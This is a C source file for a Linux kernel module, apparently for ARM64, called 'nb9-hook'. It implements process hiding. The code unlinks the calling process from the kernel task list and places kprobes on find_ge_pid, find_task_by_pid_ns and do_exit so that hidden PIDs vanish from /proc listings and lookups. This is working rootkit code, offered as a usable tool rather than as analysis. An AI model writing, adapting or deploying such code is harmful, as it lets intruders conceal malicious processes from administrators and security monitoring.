/*
 * SPDX-License-Identifier: MIT
 * License: MIT
 *
 * nb9-hook
 * Author: mahdi bin iqbal <islamdmahadi943@gmail.com>
 * Copyright (c) 2026 mahdi bin iqbal <islamdmahadi943@gmail.com>
 */

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/sched.h>
#include <linux/sched/task.h>
#include <linux/sched/signal.h>
#include <linux/pid.h>
#include <linux/pid_namespace.h>
#include <linux/list.h>
#include <linux/kprobes.h>
#include <linux/kallsyms.h>
#include <linux/spinlock.h>

#include "nb9.h"

static s32 hid_pids[NB9_MAX_TASKS];
static int hid_n;
static bool nb9_exit_kp_ok;

static bool nb9_pid_hidden_locked(s32 pid, int *slot)
{
	int i;

	for (i = 0; i < hid_n; i++) {
		if (hid_pids[i] == pid) {
			if (slot)
				*slot = i;
			return true;
		}
	}
	return false;
}

static void nb9_hidden_remove_locked(int slot)
{
	hid_pids[slot] = hid_pids[hid_n - 1];
	hid_n--;
}

long nb9_cmd_hide(void)
{
	struct task_struct *leader;
	s32 pid = current->tgid;
	unsigned long flags;

	if (!nb9_exit_kp_ok)
		return -EOPNOTSUPP;

	leader = current->group_leader;

	write_lock_irqsave(&tasklist_lock, flags);

	if (nb9_pid_hidden_locked(pid, NULL)) {
		write_unlock_irqrestore(&tasklist_lock, flags);
		return 0;
	}
	if (hid_n >= NB9_MAX_TASKS) {
		write_unlock_irqrestore(&tasklist_lock, flags);
		return -ENOSPC;
	}

	if (!list_empty(&leader->tasks))
		list_del_rcu(&leader->tasks);

	hid_pids[hid_n++] = pid;
	write_unlock_irqrestore(&tasklist_lock, flags);

	NB9_LOG(NB9_NAME ": hidden pid %d\n", pid);
	return 0;
}

long nb9_cmd_recover(void)
{
	s32 pid = current->tgid;
	unsigned long flags;
	int slot;

	write_lock_irqsave(&tasklist_lock, flags);
	if (!nb9_pid_hidden_locked(pid, &slot)) {
		write_unlock_irqrestore(&tasklist_lock, flags);
		return 0;
	}

	list_add_tail_rcu(&current->group_leader->tasks, &init_task.tasks);
	nb9_hidden_remove_locked(slot);
	write_unlock_irqrestore(&tasklist_lock, flags);

	NB9_LOG(NB9_NAME ": recovered pid %d\n", pid);
	return 0;
}

static unsigned long nb9_guard_addr[2];
static unsigned long nb9_guard_end[2];
static int nb9_guard_n;
static bool nb9_pid_guard_ok;
static bool nb9_pid_krp_ok;

static unsigned long nb9_rd_addr[2];
static unsigned long nb9_rd_end[2];
static int nb9_rd_n;
static bool nb9_readdir_ok;
static bool nb9_readdir_kp_ok;

struct nb9_pid_guard {
	s32 self;
};

static bool nb9_pid_hidden_racy(s32 pid)
{
	int i, n = READ_ONCE(hid_n);

	for (i = 0; i < n; i++) {
		if (READ_ONCE(hid_pids[i]) == pid)
			return true;
	}
	return false;
}

static bool nb9_pid_hidden_ns(s32 nr, struct pid_namespace *ns)
{
	int i, n = READ_ONCE(hid_n);

	for (i = 0; i < n; i++) {
		s32 tgid = READ_ONCE(hid_pids[i]);

		if (ns == &init_pid_ns) {
			if (tgid == nr)
				return true;
		} else {
			struct pid *pid = find_pid_ns(tgid, &init_pid_ns);

			if (pid && pid_nr_ns(pid, ns) == nr)
				return true;
		}
	}
	return false;
}

static bool nb9_caller_in(unsigned long lr, const unsigned long *lo,
			  const unsigned long *hi, int n)
{
	int i;

	for (i = 0; i < n; i++) {
		if (lr >= lo[i] && lr < hi[i])
			return true;
	}
	return false;
}

static bool nb9_proc_caller(unsigned long lr)
{
	return nb9_caller_in(lr, nb9_guard_addr, nb9_guard_end, nb9_guard_n);
}

static int nb9_readdir_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct pid_namespace *ns;
	s32 nr;

	if (!READ_ONCE(nb9_readdir_ok) || !READ_ONCE(hid_n))
		return 0;
	if (!nb9_caller_in(regs->regs[30], nb9_rd_addr, nb9_rd_end,
			   nb9_rd_n))
		return 0;

	nr = (s32)regs->regs[0];
	ns = (struct pid_namespace *)regs->regs[1];

	while (nr > 0 && nb9_pid_hidden_ns(nr, ns))
		nr++;
	if (nr != (s32)regs->regs[0])
		regs->regs[0] = (unsigned long)(long)nr;
	return 0;
}

static struct kprobe nb9_readdir_kp = {
	.symbol_name = "find_ge_pid",
	.pre_handler = nb9_readdir_pre,
};

static int nb9_pid_guard_entry(struct kretprobe_instance *ri,
			       struct pt_regs *regs)
{
	struct nb9_pid_guard *g = (struct nb9_pid_guard *)ri->data;

	if (!READ_ONCE(nb9_pid_guard_ok) || !READ_ONCE(hid_n))
		return 1;
	if (!nb9_proc_caller(regs->regs[30]))
		return 1;

	g->self = current->tgid;
	return 0;
}

static int nb9_pid_guard_ret(struct kretprobe_instance *ri,
			     struct pt_regs *regs)
{
	struct nb9_pid_guard *g = (struct nb9_pid_guard *)ri->data;
	struct task_struct *task = (struct task_struct *)regs->regs[0];

	if (task && task->tgid != g->self && nb9_pid_hidden_racy(task->tgid))
		regs->regs[0] = 0;
	return 0;
}

static struct kretprobe nb9_pid_krp = {
	.kp.symbol_name = "find_task_by_pid_ns",
	.entry_handler = nb9_pid_guard_entry,
	.handler = nb9_pid_guard_ret,
	.data_size = sizeof(struct nb9_pid_guard),
	.maxactive = 64,
};

static int nb9_exit_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct task_struct *leader = current->group_leader;
	unsigned long flags;
	int slot;

	if (!READ_ONCE(hid_n) || current != leader)
		return 0;

	write_lock_irqsave(&tasklist_lock, flags);
	if (nb9_pid_hidden_locked(current->tgid, &slot)) {
		list_add_tail_rcu(&leader->tasks, &init_task.tasks);
		nb9_hidden_remove_locked(slot);
	}
	write_unlock_irqrestore(&tasklist_lock, flags);
	return 0;
}

static struct kprobe nb9_exit_kp = {
	.symbol_name = "do_exit",
	.pre_handler = nb9_exit_pre,
};

int nb9_proc_init(void)
{
	static const char *const lookup_syms[] = {
		"proc_pid_lookup", "proc_task_lookup",
	};
	static const char *const readdir_syms[] = {
		"next_tgid", "proc_pid_readdir",
	};
	int ret, i;
	unsigned long addr, size, offset;

	ret = register_kprobe(&nb9_exit_kp);
	if (ret) {
		NB9_WARN(NB9_NAME ": do_exit kprobe unavailable: %d\n", ret);
		nb9_exit_kp_ok = false;
	} else {
		nb9_exit_kp_ok = true;
	}

	for (i = 0; i < ARRAY_SIZE(lookup_syms); i++) {
		addr = kallsyms_lookup_name(lookup_syms[i]);
		size = 0;
		offset = 0;
		if (!addr || !kallsyms_lookup_size_offset(addr, &size, &offset)
		    || !size)
			continue;
		nb9_guard_addr[nb9_guard_n] = addr;
		nb9_guard_end[nb9_guard_n] = addr + size;
		nb9_guard_n++;
	}

	if (nb9_guard_n) {
		ret = register_kretprobe(&nb9_pid_krp);
		if (ret) {
			NB9_WARN(NB9_NAME ": /proc pid lookup guard"
				 " unavailable: %d\n", ret);
		} else {
			nb9_pid_krp_ok = true;
			nb9_pid_guard_ok = true;
		}
	} else {
		NB9_WARN(NB9_NAME ": proc lookup symbols missing, direct"
			 " /proc scan guard disabled\n");
	}

	for (i = 0; i < ARRAY_SIZE(readdir_syms); i++) {
		addr = kallsyms_lookup_name(readdir_syms[i]);
		size = 0;
		offset = 0;
		if (!addr || !kallsyms_lookup_size_offset(addr, &size, &offset)
		    || !size)
			continue;
		nb9_rd_addr[nb9_rd_n] = addr;
		nb9_rd_end[nb9_rd_n] = addr + size;
		nb9_rd_n++;
	}

	if (nb9_rd_n) {
		ret = register_kprobe(&nb9_readdir_kp);
		if (ret) {
			NB9_WARN(NB9_NAME ": /proc readdir guard unavailable:"
				 " %d\n", ret);
		} else {
			nb9_readdir_kp_ok = true;
			nb9_readdir_ok = true;
		}
	} else {
		NB9_WARN(NB9_NAME ": proc readdir symbols missing, /proc"
			 " listing guard disabled\n");
	}

	return 0;
}

void nb9_proc_exit(void)
{
	unsigned long flags;
	int i;

	write_lock_irqsave(&tasklist_lock, flags);
	for (i = 0; i < hid_n; i++) {
		struct pid *pid = find_pid_ns(hid_pids[i], &init_pid_ns);
		struct task_struct *task = pid ? pid_task(pid, PIDTYPE_PID) : NULL;

		if (!task || !task->group_leader)
			continue;
		list_add_tail_rcu(&task->group_leader->tasks, &init_task.tasks);
	}
	hid_n = 0;
	write_unlock_irqrestore(&tasklist_lock, flags);

	if (nb9_exit_kp_ok)
		unregister_kprobe(&nb9_exit_kp);
	nb9_exit_kp_ok = false;

	WRITE_ONCE(nb9_readdir_ok, false);
	if (nb9_readdir_kp_ok)
		unregister_kprobe(&nb9_readdir_kp);
	nb9_readdir_kp_ok = false;

	WRITE_ONCE(nb9_pid_guard_ok, false);
	if (nb9_pid_krp_ok)
		unregister_kretprobe(&nb9_pid_krp);
	nb9_pid_krp_ok = false;
}
